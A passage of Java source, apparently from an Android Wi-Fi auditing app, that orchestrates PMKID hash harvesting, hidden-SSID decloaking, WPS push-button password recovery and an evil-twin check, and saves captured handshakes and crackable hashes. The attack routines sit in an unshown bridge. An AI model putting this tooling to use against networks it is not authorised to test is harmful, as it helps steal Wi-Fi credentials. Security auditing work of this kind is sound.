        if (accessPoint == null || scanning || attacking || capturing || harvestingPmkid
                || auditing || walking
                || (autoAttacking && Thread.currentThread() != autoThread)) {
            return;
        }
        harvestingPmkid = true;
        pmkid = null;
        pmkidBssid = accessPoint.bssid;
        pmkidAnnounced = false;
        error = null;
        logs.clear();
        liveClients = Collections.emptyMap();
        fire();

        Future<?> task = engine.submit(() -> {
            try {
                addLog("PMKID harvest: " + accessPoint.bssid + "  ch " + accessPoint.channel);
                if (!connectAdapter(null, true)) {
                    return;
                }
                Data.Pmkid result = bridge.pmkidAttack(
                        accessPoint.bssid,
                        accessPoint.ssid,
                        accessPoint.channel,
                        Math.max(15, timeoutSeconds),
                        pmkidStagingFolder(),
                        line -> handleStreamedLog(line, null, null));
                if (result.ok && result.harvested && result.hasFile()) {
                    publishPmkid(result);
                }
                pmkid = result;
                if (!result.ok) {
                    addLog("PMKID error: " + result.error);
                } else if (result.harvested) {
                    addLog("PMKID harvested: " + result.pmkid
                            + "  →  " + result.displayPath());
                } else {
                    addLog(result.error.isEmpty()
                            ? "No PMKID: the AP answered without a PMKID KDE."
                            : result.error);
                }
            } catch (Throwable t) {
                Data.Pmkid failed = new Data.Pmkid();
                failed.error = message(t);
                pmkid = failed;
                error = mapError(message(t));
                addLog("PMKID error: " + message(t));
            } finally {
                harvestingPmkid = false;
                fire();
            }
        });
        running = task;
    }

    public void cancelPmkidHarvest() {
        cancelCurrent();
        harvestingPmkid = false;
        addLog("PMKID harvest stopped by the user.");
        fire();
    }

    /** True when the stored PMKID result belongs to {@code bssid}. */
    public boolean pmkidResultFor(String bssid) {
        return pmkid != null
                && bssid != null && !bssid.isEmpty()
                && pmkidBssid != null && !pmkidBssid.isEmpty()
                && pmkidBssid.equalsIgnoreCase(bssid);
    }

    /**
     * Forgets the last harvest when the PMKID screen opens. Every visit starts
     * clean: the hash is already in the user's folder, so showing its banner again
     * on the next visit only looks like a repeated result. A harvest that is still
     * running is left untouched.
     */
    public void resetPmkid() {
        if (harvestingPmkid) {
            return;
        }
        if (pmkid == null && (pmkidBssid == null || pmkidBssid.isEmpty())) {
            return;
        }
        pmkid = null;
        pmkidBssid = "";
        pmkidAnnounced = false;
        fire();
    }

    // ------------------------------------------------------------------ wps lab

    /**
     * Starts one audit action on {@code accessPoint}. Only one runs at a time and
     * it holds the radio for the engine tools; {@code known_pins} is offline.
     */
    private boolean beginAudit(AccessPoint accessPoint, String tool) {
        if (accessPoint == null || scanning || attacking || capturing
                || harvestingPmkid || auditing || walking || autoAttacking) {
            return false;
        }
        auditing = true;
        auditTool = tool;
        auditBssid = accessPoint.bssid;
        decloak = null;
        pbc = null;
        evilTwin = null;
        error = null;
        logs.clear();
        fire();
        return true;
    }

    private void endAudit() {
        auditing = false;
        fire();
    }

    /** Hidden SSID guess: one bounded decloak campaign on the AP's channel. */
    public void runDecloak(final AccessPoint accessPoint) {
        if (!beginAudit(accessPoint, "decloak")) {
            return;
        }
        Future<?> task = engine.submit(() -> {
            try {
                addLog("Decloak: " + accessPoint.bssid + "  ch " + accessPoint.channel);
                if (!connectAdapter(null, true)) {
                    return;
                }
                Data.Decloak result = bridge.decloak(
                        accessPoint.bssid,
                        accessPoint.ssid,
                        accessPoint.channel,
                        45f,
                        line -> handleStreamedLog(line, null, null));
                decloak = result;
                if (!result.error.isEmpty()) {
                    error = mapError(result.error);
                    addLog("Decloak error: " + result.error);
                } else if (result.ok) {
                    addLog("Hidden SSID revealed: " + result.ssid);
                } else {
                    addLog("No name matched after " + result.sent + "/"
                            + result.planned + " probes.");
                }
            } catch (Throwable t) {
                Data.Decloak failed = new Data.Decloak();
                failed.error = message(t);
                decloak = failed;
                error = mapError(message(t));
                addLog("Decloak error: " + message(t));
            } finally {
                endAudit();
            }
        });
        running = task;
    }

    /** PBC WPS: associate only while the AP's button window is open. */
    public void runPbc(final AccessPoint accessPoint) {
        if (!beginAudit(accessPoint, "pbc")) {
            return;
        }
        Future<?> task = engine.submit(() -> {
            try {
                addLog("PBC WPS: " + accessPoint.bssid
                        + "  ch " + accessPoint.channel);
                addLog("One attempt: press the router's WPS button before starting, then wait.");
                if (!connectAdapter(null, true)) {
                    return;
                }
                Data.Pbc result = bridge.pbcCapture(
                        accessPoint.bssid,
                        accessPoint.ssid,
                        accessPoint.channel,
                        60f,
                        line -> handleStreamedLog(line, null, null));
                pbc = result;
                if (!result.error.isEmpty()) {
                    error = mapError(result.error);
                    addLog("PBC WPS error: " + result.error);
                } else if (result.ok) {
                    addLog("Password recovered. It is shown on screen and never uploaded.");
                } else {
                    addLog("No PSK: " + (result.detail.isEmpty()
                            ? "no WPS button window answered."
                            : result.detail));
                }
            } catch (Throwable t) {
                Data.Pbc failed = new Data.Pbc();
                failed.error = message(t);
                pbc = failed;
                error = mapError(message(t));
                addLog("PBC WPS error: " + message(t));
            } finally {
                endAudit();
            }
        });
        running = task;
    }

    public void cancelAudit() {
        if (!auditing) {
            return;
        }
        cancelCurrent();
        auditing = false;
        addLog("Audit stopped by the user.");
        fire();
    }

    /** Clears the previous audit result when its screen opens. */
    public void resetAudit() {
        if (auditing) {
            return;
        }
        auditTool = "";
        auditBssid = "";
        decloak = null;
        pbc = null;
        evilTwin = null;
        error = null;
        logs.clear();
        fire();
    }

    /**
     * Read-only evil-twin check: compares every BSSID that advertises the same
     * name in the last scan. Nothing is transmitted; the APs are already known.
     */
    public void runEvilTwin(final AccessPoint accessPoint) {
        if (!beginAudit(accessPoint, "eviltwin")) {
            return;
        }
        Future<?> task = engine.submit(() -> {
            try {
                String name = accessPoint.ssid == null ? "" : accessPoint.ssid;
                addLog("Evil twin check: comparing every BSSID that uses \""
                        + name + "\". Nothing is transmitted.");
                Data.EvilTwin result = new Data.EvilTwin();
                List<AccessPoint> all = accessPoints;
                Set<String> ouis = new HashSet<>();
                Set<String> security = new HashSet<>();
                if (all != null) {
                    for (AccessPoint other : all) {
                        if (other == null || other.ssid == null || other.isHidden()) {
                            continue;
                        }
                        if (!other.ssid.equalsIgnoreCase(name)) {
                            continue;
                        }
                        result.aps.add(other);
                        String bssid = other.bssid == null
                                ? "" : other.bssid.toUpperCase(Locale.US);
                        ouis.add(bssid.length() >= 8 ? bssid.substring(0, 8) : bssid);
                        security.add(other.encryption == null || other.encryption.trim().isEmpty()
                                ? "OPEN"
                                : other.encryption.trim().toUpperCase(Locale.US));
                    }
                }
                result.differentVendor = ouis.size() > 1;
                result.downgrade = security.size() > 1;
                // Keep the working state visible long enough to read.
                try {
                    Thread.sleep(900);
                } catch (InterruptedException interrupted) {
                    Thread.currentThread().interrupt();
                }
                evilTwin = result;
                addLog(result.aps.size() < 2
                        ? "No other BSSID uses this name."
                        : result.aps.size() + " BSSID(s) use this name.");
            } catch (Throwable t) {
                Data.EvilTwin failed = new Data.EvilTwin();
                failed.ok = false;
                failed.error = message(t);
                evilTwin = failed;
                error = mapError(message(t));
                addLog("Evil twin check error: " + message(t));
            } finally {
                endAudit();
            }
        });
        running = task;
    }

    /** Private working folder; the .hc22000 file is copied out right after the run. */
    private String pmkidStagingFolder() {
        return new File(context.getCacheDir(), "pmkid").getAbsolutePath();
    }

    /**
     * Copies the harvested hash into {@code Download/<folder>/hc22000}. On any
     * failure the private path is kept and shown, never a save that did not happen.
     */
    private void publishPmkid(Data.Pmkid result) {
        File src = new File(result.path);
        if (!src.isFile()) {
            return;
        }
        Published published = publishFile(src, "application/octet-stream", "hc22000");
        if (published == null) {
            return;
        }
        result.publicPath = published.path;
        result.publicUri = published.uri;
        if (src.delete()) {
            result.path = published.path;
        }
    }

    /** Private working folder; pcap files are copied out of it right after capture. */
    private String handshakeStagingFolder() {
        return new File(context.getCacheDir(), "handshake").getAbsolutePath();
    }

    /** Default folder name shown in the UI: Download/Hanshake. */
    public static final String HANDSHAKE_FOLDER_NAME = Prefs.DEFAULT_HANDSHAKE_FOLDER;

    /**
     * Folder the user will find in a file manager. When a SAF folder was picked
     * in Settings its display name is returned; otherwise it is the absolute
     * Download/&lt;folder&gt; path.
     */
    public String handshakeFolder() {
        String tree = prefs.handshakeTreeUri();
        if (!tree.isEmpty()) {
            String name = treeDocumentName(Uri.parse(tree));
            return name.isEmpty() ? tree : "Documents/" + name;
        }
        File downloads = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS);
        return new File(downloads, prefs.handshakeFolderName()).getAbsolutePath();
    }

    /**
     * Copies the staged pcap and hc22000 files into their public folders:
     * {@code Download/<folder>/pcap} and {@code Download/<folder>/hc22000}.
     * A SAF folder wins when the user picked one; otherwise MediaStore writes
     * under Download on Android 10+ (no permission needed) and the public
     * folder directly on older releases. On any failure the private path is
     * kept and reported honestly instead of claiming a save that did not happen.
     */
    private void publishHandshake(Data.Handshake result) {
        File pcap = new File(result.path);
        if (pcap.isFile()) {
            Published published = publishFile(pcap, "application/vnd.tcpdump.pcap", "pcap");
            if (published != null) {
                result.publicPath = published.path;
                result.publicUri = published.uri;
                if (pcap.delete()) {
                    result.path = published.path;
                }
            }
        }
        if (result.hc22000Path == null || result.hc22000Path.trim().isEmpty()) {
            return;
        }
        File hc = new File(result.hc22000Path);
        if (!hc.isFile()) {
            return;
        }
        Published published = publishFile(hc, "application/octet-stream", "hc22000");
        if (published != null) {
            result.publicHc22000Path = published.path;
            result.publicHc22000Uri = published.uri;
            if (hc.delete()) {
                result.hc22000Path = published.path;
            }
        }
    }

    /** Where a published file ended up: display path plus content URI (if any). */
    private static final class Published {
        final String path;
        final String uri;

        Published(String path, String uri) {
            this.path = path;
            this.uri = uri;
        }
    }

    /**
     * Publishes a generated text file (converted {@code .hc22000}, a merged hash
     * set, a CSV export) next to the captures, in {@code <folder>/<subfolder>}.
     *
     * <p>The text is staged in the app cache first so the existing SAF/MediaStore
     * writers can copy it like any capture file. Returns the display path, or
     * {@code ""} when the save failed; never a path that does not exist.
     */
    public String publishText(String name, String text, String mime, String subfolder) {
        return publishBytes(name, text == null ? new byte[0] : text.getBytes(StandardCharsets.UTF_8),
                mime, subfolder);
    }

    public String publishBytes(String name, byte[] data, String mime, String subfolder) {
        File dir = new File(context.getCacheDir(), "export");
        //noinspection ResultOfMethodCallIgnored
        dir.mkdirs();
        File staged = new File(dir, name);
        try (FileOutputStream out = new FileOutputStream(staged)) {
            out.write(data == null ? new byte[0] : data);
        } catch (Exception e) {
            return "";
        }
        Published published = publishFile(staged, mime, subfolder);
        //noinspection ResultOfMethodCallIgnored
        staged.delete();
        return published == null ? "" : published.path;
    }

    /**
     * Publishes one file into {@code <chosen folder>/<subfolder>}. A SAF tree
     * wins when the user picked one; otherwise {@code Download/<folder>/<subfolder>}.
     */
    private Published publishFile(File src, String mime, String subfolder) {
        String tree = prefs.handshakeTreeUri();
        if (!tree.isEmpty()) {
            Published published = publishToTree(src, mime, subfolder, Uri.parse(tree));
            if (published != null) {
                return published;
            }
        }
        return publishToDownloads(src, mime, subfolder);
    }

    /** Writes the file into the SAF tree the user picked, creating the subfolder. */
    private Published publishToTree(File src, String mime, String subfolder, Uri treeUri) {
        try {
            String rootId = DocumentsContract.getTreeDocumentId(treeUri);
            Uri parent = DocumentsContract.buildDocumentUriUsingTree(treeUri, rootId);
            if (subfolder != null && !subfolder.isEmpty()) {
                parent = treeChild(treeUri, parent, subfolder,
                        DocumentsContract.Document.MIME_TYPE_DIR);
                if (parent == null) {
                    return null;
                }
            }
            String name = src.getName();
            Uri child = DocumentsContract.createDocument(context.getContentResolver(), parent,
                    mime, name);
            if (child == null) {
                return null;
            }
            try (InputStream in = new FileInputStream(src);
                 OutputStream out = context.getContentResolver().openOutputStream(child)) {
                if (out == null) {
                    context.getContentResolver().delete(child, null, null);
                    return null;
                }
                copy(in, out);
            }
            String folder = treeDocumentName(treeUri);
            String path = folder.isEmpty() ? "Documents" : "Documents/" + folder;
            if (subfolder != null && !subfolder.isEmpty()) {
                path += "/" + subfolder;
            }
            return new Published(path + "/" + name, child.toString());
        } catch (Exception ignored) {
            return null;
        }
    }

    /** An existing child document of {@code parent}, created when absent. */
    private Uri treeChild(Uri treeUri, Uri parent, String name, String mime) {
        Uri children = DocumentsContract.buildChildDocumentsUriUsingTree(
                treeUri, DocumentsContract.getDocumentId(parent));
        try (Cursor cursor = context.getContentResolver().query(children,
                new String[]{DocumentsContract.Document.COLUMN_DOCUMENT_ID,
                        DocumentsContract.Document.COLUMN_DISPLAY_NAME},
                null, null, null)) {
            while (cursor != null && cursor.moveToNext()) {
                if (name.equals(cursor.getString(1))) {
                    return DocumentsContract.buildDocumentUriUsingTree(
                            treeUri, cursor.getString(0));
                }
            }
        } catch (Exception ignored) {
            // fall through and try to create it
        }
        try {
            return DocumentsContract.createDocument(
                    context.getContentResolver(), parent, mime, name);
        } catch (Exception ignored) {
            return null;
        }
    }

    /** Public Download/&lt;folder&gt;/&lt;subfolder&gt; target, MediaStore on Android 10+. */
    private Published publishToDownloads(File src, String mime, String subfolder) {
        String folderName = prefs.handshakeFolderName();
        String suffix = subfolder == null || subfolder.isEmpty() ? "" : "/" + subfolder;
        String relative = Environment.DIRECTORY_DOWNLOADS + "/" + folderName + suffix;
        String name = src.getName();
        String folder = new File(
                Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS),
                folderName + suffix).getAbsolutePath();
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                ContentValues values = new ContentValues();
                values.put(MediaStore.MediaColumns.DISPLAY_NAME, name);
                values.put(MediaStore.MediaColumns.MIME_TYPE, mime);
                values.put(MediaStore.MediaColumns.RELATIVE_PATH, relative);
                values.put(MediaStore.MediaColumns.IS_PENDING, 1);
                Uri uri = context.getContentResolver()
                        .insert(MediaStore.Downloads.EXTERNAL_CONTENT_URI, values);
                if (uri == null) {
                    return null;
                }
                try (InputStream in = new FileInputStream(src);
                     OutputStream out = context.getContentResolver().openOutputStream(uri)) {
                    if (out == null) {
                        context.getContentResolver().delete(uri, null, null);
                        return null;
                    }
                    copy(in, out);
                }
                ContentValues done = new ContentValues();
                done.put(MediaStore.MediaColumns.IS_PENDING, 0);
                context.getContentResolver().update(uri, done, null, null);
                return new Published(new File(folder, name).getAbsolutePath(), uri.toString());
            }
            File dir = new File(folder);
            if (!dir.isDirectory() && !dir.mkdirs()) {
                return null;
            }
            File dst = new File(dir, name);
            try (InputStream in = new FileInputStream(src);
                 OutputStream out = new FileOutputStream(dst)) {
                copy(in, out);
            }
            return new Published(dst.getAbsolutePath(), "");
        } catch (Exception ignored) {
            return null;
        }
    }

    /** Human-readable name of a SAF folder, used only for display. */
    private String treeDocumentName(Uri treeUri) {
        try {
            Uri doc = DocumentsContract.buildDocumentUriUsingTree(
                    treeUri, DocumentsContract.getTreeDocumentId(treeUri));
            try (Cursor cursor = context.getContentResolver().query(
                    doc, new String[]{DocumentsContract.Document.COLUMN_DISPLAY_NAME},
                    null, null, null)) {
                if (cursor != null && cursor.moveToFirst()) {
                    String name = cursor.getString(0);
                    if (name != null && !name.trim().isEmpty()) {
                        return name.trim();
                    }
                }
            }
        } catch (Exception ignored) {
            // fall through to the URI's last segment
        }
        String last = treeUri.getLastPathSegment();
        return last == null ? "" : last;
    }

    private static void copy(InputStream in, OutputStream out) throws java.io.IOException {
        byte[] buffer = new byte[64 * 1024];
        int read;
        while ((read = in.read(buffer)) != -1) {
            out.write(buffer, 0, read);
        }
        out.flush();
    }

    /** Records a really-saved, crackability-checked handshake in the local history. */
    private void recordHandshake(AccessPoint ap, Data.Handshake handshake) {
        HistoryStore.Entry entry = new HistoryStore.Entry();
        entry.type = HistoryStore.TYPE_HANDSHAKE;
        entry.ssid = ap == null ? "" : ap.ssid;
        entry.bssid = ap == null ? "" : ap.bssid;
        entry.vendor = ap == null ? "" : ap.vendor;
        entry.model = ap == null ? "" : ap.model;
        entry.channel = ap == null ? 0 : ap.channel;
        entry.path = handshake.displayPath();
        entry.frames = handshake.frames;
        entry.clients = handshake.clients;
        entry.complete = handshake.complete;
        entry.timestamp = System.currentTimeMillis();
        history.add(entry);
        // Keep the final client table on screen for the result, but drop the
        // scan-list counts so the next scan starts clean.
        List<AccessPoint> copy = new ArrayList<>(accessPoints);
        for (AccessPoint point : copy) {
            point.clients = 0;
        }
        accessPoints = copy;
    }

    /** Records a network whose PIN or password was really recovered. */
    private void recordCredentials(AccessPoint ap, String pin, String psk) {
        if (ap == null) {
            return;
        }
        HistoryStore.Entry entry = new HistoryStore.Entry();
        entry.type = HistoryStore.TYPE_CREDENTIALS;
        entry.ssid = ap.ssid;
        entry.bssid = ap.bssid;
        entry.vendor = ap.vendor;
        entry.model = ap.model;
        entry.channel = ap.channel;
        entry.pin = pin == null ? "" : pin;
        entry.psk = psk == null ? "" : psk;
        entry.complete = true;
        entry.timestamp = System.currentTimeMillis();
        history.add(entry);
    }

    public void cancelAttack() {
        cancelCurrent();
        attacking = false;
        stage = Stage.FAILED;
        addLog("Stopped by the user.");
        fire();
    }

    private void cancelCurrent() {
        Future<?> task = running;
        if (task != null) {
            task.cancel(true);
        }
        bridge.cancelScan();
        engine.submit(this::closeSession);
    }

    // -------------------------------------------------------------- driver test

    public void testDriver(final DriverTestListener listener) {
        engine.submit(() -> {
            List<DriverStep> steps;
            try {
                closeSession();
                UsbDevice device = usb.findAttached();
                if (device == null) {
                    steps = Collections.singletonList(
                            new DriverStep("Find adapter", false, "No USB device on OTG"));
                } else {
                    if (!usb.hasPermission(device)) {
                        usb.awaitPermission(device, 15_000L);
                    }
                    if (!usb.hasPermission(device)) {
                        steps = Collections.singletonList(
                                new DriverStep("USB permission", false, "Denied by the user"));
                    } else {
                        UsbOtg.Opened opened = usb.open(device);
                        if (opened == null) {
                            steps = Collections.singletonList(
                                    new DriverStep("Open USB device", false, "openDevice() returned null"));
                        } else {
                            try {
                                steps = bridge.testDriver(
                                        opened.fd,
                                        device.getVendorId(),
                                        device.getProductId(),
                                        nativeLibDir(),
                                        override()
                                );
                            } finally {
                                usb.close();
                            }
                        }
                    }
                }
            } catch (Throwable t) {
                steps = Collections.singletonList(new DriverStep("Driver test", false, message(t)));
            }
            final List<DriverStep> result = steps;
            main.post(() -> listener.onSteps(result));
        });
    }

    public Data.UsbAdapter currentAdapter() {
        return usb.describe(usb.findAttached());
    }

    /** True while the adapter session (and therefore the raw monitor RX) is up. */
    public boolean isSessionOpen() {
        return sessionOpen;
    }

    /** Runs the libusb self-test on the engine thread; safe to call from the UI. */
    public void selfTest(final SelfTestListener listener) {
        engine.submit(() -> {
            final Bridge.SelfTest result = bridge.selfTest(nativeLibDir());
            main.post(() -> listener.onSelfTest(result));
        });
    }

    public void requestUsbPermission() {
        UsbDevice device = usb.findAttached();
        if (device != null && !usb.hasPermission(device)) {
            engine.submit(() -> usb.awaitPermission(device, 15_000L));
        }
    }

    // ------------------------------------------------------------------ session

    private boolean connectAdapter(DriverOverride override, boolean awaitPermission) {
        UsbDevice device = usb.findAttached();
        if (device == null) {
            closeSession();
            adapterDescription = "";
            error = PixieError.of(PixieError.Kind.NO_DEVICE);
            fire();
            return false;
        }

        if (!usb.hasPermission(device)) {
            if (!awaitPermission) {
                error = PixieError.of(PixieError.Kind.USB_PERMISSION);
                fire();
                return false;
            }
            if (!usb.awaitPermission(device, 15_000L)) {
                error = PixieError.of(PixieError.Kind.USB_PERMISSION);
                fire();
                return false;
            }
        }

        DriverOverride effective = override != null ? override : prefs.driverOverride();
        if (effective != null && !effective.isManual()) {
            effective = null;
        }

        String key = device.getVendorId() + ":" + device.getProductId() + ":" + device.getDeviceName();
        if (sessionOpen && usb.isConnectedTo(device) && key.equals(sessionKey)
                && sameOverride(effective, sessionOverride)) {
            error = null;
            return true;
        }

        // Python/libusb must be torn down before the Android connection is closed.
        closeSession();

        UsbOtg.Opened opened = usb.open(device);
        if (opened == null) {
            error = PixieError.of(PixieError.Kind.INTERFACE_CLAIM);
            fire();
            return false;
        }

        Bridge.StartResult result = bridge.start(
                opened.fd,
                device.getVendorId(),
                device.getProductId(),
                nativeLibDir(),
                effective
        );

        if (!result.ok) {
            closeSession();
            adapterDescription = "";
            String raw = result.error + ": " + result.detail;
            if (!result.suggested.isEmpty()) {
                raw += " (suggested: " + result.suggested + ")";
            }
            error = mapError(raw);
            fire();
            return false;
        }

        sessionOpen = true;
        sessionKey = key;
        sessionOverride = effective;
        adapterDescription = result.adapter;
        error = null;
        fire();
        return true;
    }

    private void closeSession() {
        boolean hadSession = sessionOpen || usb.hasConnection();
        sessionOpen = false;
        sessionKey = null;
        sessionOverride = null;
        if (hadSession) {
            bridge.cancelScan();
            bridge.close();
            usb.close();
        }
    }

    public void handleUsbDetached() {
        main.post(() -> {
            autoStopRequested = true;
            addLog("USB adapter disconnected.");
            bridge.cancelScan();
            Future<?> task = running;
            if (task != null) {
                task.cancel(true);
            }
            engine.submit(this::closeSession);
            scanning = false;
            attacking = false;
            capturing = false;
            harvestingPmkid = false;
            walking = false;
            stage = Stage.FAILED;
            adapterDescription = "";
            error = PixieError.of(PixieError.Kind.USB_DETACHED);
            postState();
        });
    }

    public void shutdown() {
        main.removeCallbacks(ticker);
        walking = false;
        autoStopRequested = true;
        bridge.cancelScan();
        Future<?> task = running;
        if (task != null) {
            task.cancel(true);
        }
        autoExecutor.shutdownNow();
        engine.submit(this::closeSession);
        engine.shutdown();
    }

    // ------------------------------------------------------------------- logs

    private void handleStreamedLog(String line, String pin, String psk) {
        if (line == null) {
            return;
        }
        if (line.startsWith("[CLIENTS] ")) {
            applyClientSnapshot(line.substring("[CLIENTS] ".length()));
            return;
        }
        if (line.contains("[STAGE] OFFLINE_SEARCH")) {
            setStage(Stage.OFFLINE);
            return;
        }
        if (line.contains("[STAGE] VERIFY_PIN")) {
            setStage(Stage.VERIFY);
            return;
        }
        if (line.contains("[STAGE] PASSWORD")) {
            setStage(Stage.PASSWORD);
            return;
        }
        addLog(redact(line, pin, psk));
    }

    /**
     * Parses one {@code [CLIENTS] {...}} snapshot from Python (every ~0.5 s) and
     * refreshes the per-network client counts, airodump-ng style. The list is
     * replaced with a new instance so the RecyclerView rebinds and shows the
     * new counts without a full rescan.
     */
    private void applyClientSnapshot(String json) {
        try {
            JSONObject root = new JSONObject(json);
            JSONArray rows = root.optJSONArray("clients");
            Map<String, List<Data.Client>> next = new HashMap<>();
            Map<String, Integer> counts = new HashMap<>();
            if (rows != null) {
                for (int i = 0; i < rows.length(); i++) {
                    JSONObject row = rows.optJSONObject(i);
                    if (row == null) {
                        continue;
                    }
                    String bssid = row.optString("bssid", "").toLowerCase(Locale.US);
                    String mac = row.optString("mac", "").toLowerCase(Locale.US);
                    if (bssid.isEmpty() || mac.isEmpty()) {
                        continue;
                    }
                    Data.Client client = new Data.Client();
                    client.mac = mac;
                    client.rssi = row.optInt("rssi", -100);
                    client.ageS = (float) row.optDouble("age", 0.0);
                    List<Data.Client> list = next.get(bssid);
                    if (list == null) {
                        list = new ArrayList<>();
                        next.put(bssid, list);
                    }
                    list.add(client);
                    Integer count = counts.get(bssid);
                    counts.put(bssid, count == null ? 1 : count + 1);
                }
            }
            for (List<Data.Client> list : next.values()) {
                Collections.sort(list, (a, b) -> Integer.compare(b.rssi, a.rssi));
            }
            liveClients = next;

            List<AccessPoint> copy = new ArrayList<>(accessPoints);
            for (AccessPoint ap : copy) {
                String key = ap.bssid == null ? "" : ap.bssid.toLowerCase(Locale.US);
                Integer count = counts.get(key);
                ap.clients = count == null ? 0 : count;
            }
            accessPoints = copy;
            fire();
        } catch (Exception ignored) {
            // A malformed snapshot must never disturb the scan or the UI.
        }
    }

    /** Live clients seen on {@code bssid} (latest snapshot), newest signal first. */
    public List<Data.Client> clientsFor(String bssid) {
        if (bssid == null) {
            return Collections.emptyList();
        }
        List<Data.Client> list = liveClients.get(bssid.toLowerCase(Locale.US));
        return list == null ? Collections.emptyList() : list;
    }

    /** Local, app-private history of captured handshakes and recovered credentials. */
    public HistoryStore history() {
        return history;
    }

    private void addLog(String line) {
        final String clean = line == null ? "" : line;
        main.post(() -> {
            logs.add(clean);
            while (logs.size() > 500) {
                logs.remove(0);
            }
            postState();
        });
    }

    /** Lets a screen append a plain-language line to the same live log. */
    public void note(String line) {
        addLog(line);
    }

    private void setStage(Stage next) {
        main.post(() -> {
            stage = next;
            postState();
        });
    }

    private void scrubSecrets(String pin, String psk) {
        if ((pin == null || pin.isEmpty()) && (psk == null || psk.isEmpty())) {
            return;
        }
        main.post(() -> {
            for (int i = 0; i < logs.size(); i++) {
                logs.set(i, redact(logs.get(i), pin, psk));
            }
            postState();
        });
    }

    private static String redact(String text, String pin, String psk) {
        String clean = text == null ? "" : text;
        if (psk != null && !psk.isEmpty()) {
            clean = clean.replace(psk, "***");
        }
        if (pin != null && !pin.isEmpty()) {
            clean = clean.replace(pin, "********");
        }
        return clean;
    }

    // ------------------------------------------------------------ error mapping

    public PixieError mapError(String raw) {
        String lower = raw == null ? "" : raw.toLowerCase(Locale.US);
        if (lower.contains("permission")) {
            return PixieError.of(PixieError.Kind.USB_PERMISSION, raw);
        }
        if (lower.contains("driver_mismatch") || lower.contains("mismatch")) {
            Matcher matcher = SUGGESTED.matcher(raw == null ? "" : raw);
            return PixieError.driverMismatch(matcher.find() ? matcher.group(1).trim() : null);
        }
        if (lower.contains("no supported") || lower.contains("no usb device")) {
            return PixieError.of(PixieError.Kind.NO_DEVICE, raw);
        }
        if (lower.contains("interface")) {
            return PixieError.of(PixieError.Kind.WRONG_INTERFACE, raw);
        }
        if (lower.contains("firmware")) {
            return PixieError.of(PixieError.Kind.FIRMWARE, raw);
        }
        if (lower.contains("libusb")) {
            return PixieError.of(PixieError.Kind.LIBUSB, raw);
        }
        if (lower.contains("zerocd") || lower.contains("cd-rom")) {
            return PixieError.of(PixieError.Kind.ZEROCD, raw);
        }
        if (lower.contains("detached") || lower.contains("disconnected")) {
            return PixieError.of(PixieError.Kind.USB_DETACHED, raw);
        }
        if (lower.contains("no_m1") || lower.contains("no reply to m1")) {
            return PixieError.of(PixieError.Kind.NO_M1, raw);
        }
        if (lower.contains("association") || lower.contains("assoc_failed")) {
            return PixieError.of(PixieError.Kind.ASSOC_FAILED, raw);
        }
        if (lower.contains("timeout")) {
            return PixieError.of(PixieError.Kind.M1M3_TIMEOUT, raw);
        }
        if (lower.contains("locked")) {
            return PixieError.of(PixieError.Kind.WPS_LOCKED, raw);
        }
        if (lower.contains("rfkill") || lower.contains("radio switch")) {
            return PixieError.of(PixieError.Kind.RFKILL_OFF, raw);
        }
        if (lower.contains("bringup_failed") || lower.contains("driver")) {
            return PixieError.of(PixieError.Kind.DRIVER_INIT, raw);
        }
        return PixieError.of(PixieError.Kind.INTERNAL, raw);
    }

    private PixieError verifyError(Verify result) {
        if (result.ok) {
            return null;
        }
        if (result.configError != null && result.configError == 15) {
            return PixieError.of(PixieError.Kind.WPS_LOCKED);
        }
        if ("locked".equals(result.statusCode)) {
            return PixieError.of(PixieError.Kind.WPS_LOCKED);
        }
        String status = result.statusCode == null ? "" : result.statusCode;
        switch (status) {
            case "psk_ok":
            case "verify_declined":
                return null;
            case "no_m1":
                return PixieError.of(PixieError.Kind.NO_M1, result.detail);
            case "assoc_failed":
                return PixieError.of(PixieError.Kind.ASSOC_FAILED, result.detail);
            case "pin_ok_no_credential":
                return PixieError.of(PixieError.Kind.PIN_OK_NO_CREDENTIAL);
            case "decrypt_failed":
                return PixieError.of(PixieError.Kind.M7_DECRYPT);
            case "timeout":
                return PixieError.of(PixieError.Kind.VERIFY_TIMEOUT);
            default:
                return PixieError.verifyRejected(result.detail, result.configError, result.configErrorName);
        }
    }

    private PixieError outcomeError(AutoOutcome outcome) {
        if (outcome.engineError) {
            return PixieError.of(PixieError.Kind.ENGINE,
                    outcome.error != null ? outcome.error : outcome.detail);
        }
        String status = outcome.statusCode.isEmpty()
                ? (outcome.verify == null ? "" : outcome.verify.statusCode)
                : outcome.statusCode;
        if ("psk_ok".equals(status) || "verify_declined".equals(status)) {
            return null;
        }
        if (outcome.verify != null && outcome.verify.configError != null
                && outcome.verify.configError == 15) {
            return PixieError.of(PixieError.Kind.WPS_LOCKED);
        }
        if ("locked".equals(status)) {
            return PixieError.of(PixieError.Kind.WPS_LOCKED);
        }
        switch (status) {
            case "pin_not_found_in_session":
                return PixieError.of(PixieError.Kind.OFFLINE_CRACK,
                        outcome.crack == null ? "" : safe(outcome.crack.firstHalf));
            case "no_m1":
                return PixieError.of(PixieError.Kind.NO_M1,
                        outcome.verify == null ? outcome.detail : outcome.verify.detail);
            case "assoc_failed":
                return PixieError.of(PixieError.Kind.ASSOC_FAILED, outcome.detail);
            case "pin_ok_no_credential":
                return PixieError.of(PixieError.Kind.PIN_OK_NO_CREDENTIAL);
            case "decrypt_failed":
                return PixieError.of(PixieError.Kind.M7_DECRYPT);
            case "rejected":
                return PixieError.verifyRejected(
                        outcome.verify == null ? outcome.detail : outcome.verify.detail,
                        outcome.verify == null ? null : outcome.verify.configError,
                        outcome.verify == null ? "" : outcome.verify.configErrorName);
            case "timeout":
                return outcome.pinRecovered
                        ? PixieError.of(PixieError.Kind.VERIFY_TIMEOUT)
                        : PixieError.of(PixieError.Kind.M1M3_TIMEOUT);
            default:
                if (outcome.pinRecovered && outcome.verify != null) {
                    return verifyError(outcome.verify);
                }
                String detail = outcome.error != null
                        ? outcome.error
                        : (outcome.detail.isEmpty() ? "Attack failed" : outcome.detail);
                return mapError(detail);
        }
    }

    // ------------------------------------------------------------------ helpers

    private DriverOverride override() {
        DriverOverride value = prefs.driverOverride();
        return value.isManual() ? value : null;
    }

    private static boolean sameOverride(DriverOverride a, DriverOverride b) {
        if (a == null || b == null) {
            return a == b;
        }
        return a.mode == b.mode
                && eq(a.chipset, b.chipset)
                && eq(a.vid, b.vid)
